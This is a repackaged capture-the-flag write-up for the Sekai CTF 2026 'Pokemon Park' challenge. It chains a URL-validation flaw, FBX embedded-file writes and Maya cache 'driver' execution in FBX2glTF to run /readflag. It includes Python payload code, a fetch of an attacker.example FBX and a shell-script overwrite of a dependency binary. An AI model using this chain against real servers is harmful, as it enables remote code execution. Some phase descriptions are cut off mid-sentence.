# Pokemon Park

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ECC9B4542CFA471A`
> Repository: hax1ng/Sekai-CTF-2026
> Original path: misc/pokemon-park/README.md
> Source: https://github.com/hax1ng/Sekai-CTF-2026/blob/d9eb9564e1d098e3a45fd91d3ca91440300b73c6/misc/pokemon-park/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Sekai CTF 2026
**Difficulty:** 

## Description

The official challenge text was not recorded. From the provided source, the service is a "Pokemon Park" viewer: a small Bun + Elysia web app that serves 3D Pokemon models. Some models are already glTF/GLB; others are legacy .fbx files that are converted to GLB on the fly with FBX2glTF (the fbx2gltf npm wrapper around Autodesk's native FBX SDK). Files provided: src/index.ts, src/utils.ts — the Elysia app and helpers Dockerfile, docker-compose.yml, package.json, bun.lock readflag.cpp — the flag reader, compiled to /readflag with mode 0111 (execute-only) models/, public/ — Pokemon model assets and static frontend The flag lives behind /readflag, which is execute-only (not readable), so a pure file-read primitive is not enough — you need code execution.

## Concept

Reproduce the documented solution for Pokemon Park and recover the flag.

## Objective

Reproduce the documented solution for Pokemon Park and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/3 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Bug 1 — validation/fetch mismatch (get our own FBX loaded)
- Bug 3 — arbitrary file write via FBX embedded files

## Tools

python, file, docker

## Phases

### analysis: Initial Analysis

The interesting route is GET /api/model?filename=: loadModel() is supposed to restrict loads to /app/models: toGlb() inspects the magic bytes. Buffers starting with glTF are passed straight through; buffers starting with Kaydara FBX Binary are written to /tmp/.fbx and handed to the native converter, whose GLB output is returned base64-encoded. So the whole game is: get the server to feed an attacker-controlled FBX into FBX2glTF, then turn the native converter's legacy features into a file write,

Documented artifact:
.get("/api/model", async ({ query, set }) => {
    const input = await loadModel(query.filename)
    const glb = (await toGlb(Buffer.from(input))).toString("base64")
    const height = POKEDEX[dexOf(query.filename) ?? ""]?.height
    return { glb, isShiny: Math.random() < 1 / 16, height }
}, { query: t.Object({ filename: t.String() }) })

**Expected:** output is returned base64-encoded.

### analysis: Initial Analysis (command 2)

The interesting route is GET /api/model?filename=: loadModel() is supposed to restrict loads to /app/models: toGlb() inspects the magic bytes. Buffers starting with glTF are passed straight through; buffers starting with Kaydara FBX Binary are written to /tmp/.fbx and handed to the native converter, whose GLB output is returned base64-encoded. So the whole game is: get the server to feed an attacker-controlled FBX into FBX2glTF, then turn the native converter's legacy features into a file write,

Documented artifact:
async function loadModel(path: string) {
    let filename = decodeURIComponent(path).split("file://").pop()
    if (!filename) throw new Error("invalid model name")
    filename = normalize(filename)
    if (!filename.startsWith(MODELS_DIR) || !Bun.file(filename).exists()) {
        throw new Error("invalid model path")
    }
    let file = await fetch(path)   // <-- fetches the ORIGINAL path
    return await file.bytes()
}

**Expected:** output is returned base64-encoded.

### analysis: Bug 1 — validation/fetch mismatch (get our own FBX loaded)

loadModel validates decodeURIComponent(path).split("file://").pop() but then calls fetch(path) on the *original* string. split("file://").pop() keeps only the segment after the last file://, and fetch() ignores URL fragments (#...). So: the validator sees /app/models/pm0343_00.fbx → passes the MODELS_DIR check fetch() requests https://attacker.example/stage.fbx (fragment dropped) Result: arbitrary remote FBX upload. (Bun.file(filename).exists() also returns an unawaited Promise, so the existence

**Expected:** https://attacker.example/stage.fbx#file:///app/models/pm0343_00.fbx

### analysis: Bug 3 — arbitrary file write via FBX embedded files

FBX has an Embedding section. The FBX SDK extracts embedded files to disk using the Filename recorded in the FBX — including absolute paths. This gives an arbitrary file *write* primitive, which we use to overwrite an already-executable, world-writable dependency file: Truncating and rewriting it with O_TRUNC preserves the existing executable bit, so we get an executable shell script on disk without needing chmod.

**Expected:** /app/node_modules/typescript/bin/tsc

### analysis: Bug 4 — code execution via the Maya cache "driver" syntax

The FBX SDK supports external Maya cache files and, in its legacy FLopen-style file helper, understands a magic path syntax: When the SDK opens the cache's .mcx data file, it treats the part after @ as a *driver executable* and runs it. Pointing the driver at the executable we planted in Bug 3 turns "load a cache" into "run our script." Chained together:

**Expected:** .@:
...
bad URL validation
  -> attacker-controlled FBX
    -> embedded-file write (overwrite an executable dep)
      -> Maya cache "driver" execution runs that script
        -> /readflag > /tmp/flagout
          -> texture-read exfil embeds /tmp/flagout in the GLB

### analysis: Stage 1 — plant files

build_stage1() uses Embedding to write two files: XML_PATH — a small Maya cache descriptor XML (used by stage 2), whose *path* embeds the .@: syntax TARGET_DRIVER — the world-writable tsc file, overwritten with the /bin/sh script that runs /readflag

```python
TARGET_DRIVER = '/app/node_modules/typescript/bin/tsc'
CACHE_BASE = f'/tmp/c/desc.@{TARGET_DRIVER}:PAY/desc'
XML_PATH   = CACHE_BASE + '.xml'
FLAG_PATH  = '/tmp/flagout'

DRIVER = f'''#!/bin/sh\n/readflag > {FLAG_PATH} 2>&1\nexit 0\n'''.encode()
```

### exfiltration: Delivery and extraction

The returned GLB is parsed for its JSON/BIN chunks; each images[*].bufferView blob is scanned for SEKAI\{[^}]+\}.

```python
def call_model(base_url, model_url):
    # fragment is ignored by fetch(), but satisfies the buggy file:// validation
    filename = model_url + '#file:///app/models/pm0343_00.fbx'
    r = requests.get(base_url + '/api/model', params={'filename': filename}, ...)
    return base64.b64decode(r.json()['glb'])
```

**Expected:** returned GLB is parsed for its JSON/BIN chunks; each images[*].

### flag_recovery: Flag

Run:

```bash
python3 solve.py
```

**Expected:** <REDACTED_FLAG>

## Lessons Learned

- A tiny web bug (validating a parsed substring but fetching the original string, plus fetch() dropping URL fragments) was enough to hand attacker-controlled input to a huge native parser.
- The real attack surface was FBX2glTF / the Autodesk FBX SDK. Legacy features — embedded-file extraction, external texture reads, and Maya cache files with a custom "driver" path syntax — compose into arbitrary write + arbitrary execute + arbitrary read.
- Overwriting an existing executable file with O_TRUNC sidesteps the need for a chmod primitive: the executable bit is retained.
- When the target file is execute-only, you need code execution, not just a read. Here, execution was smuggled in through a 3D model file format.

## Source

- Repository: `hax1ng/Sekai-CTF-2026`
- Path: `misc/pokemon-park/README.md`
- Commit: `d9eb9564e1d098e3a45fd91d3ca91440300b73c6`
- URL: https://github.com/hax1ng/Sekai-CTF-2026/blob/d9eb9564e1d098e3a45fd91d3ca91440300b73c6/misc/pokemon-park/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
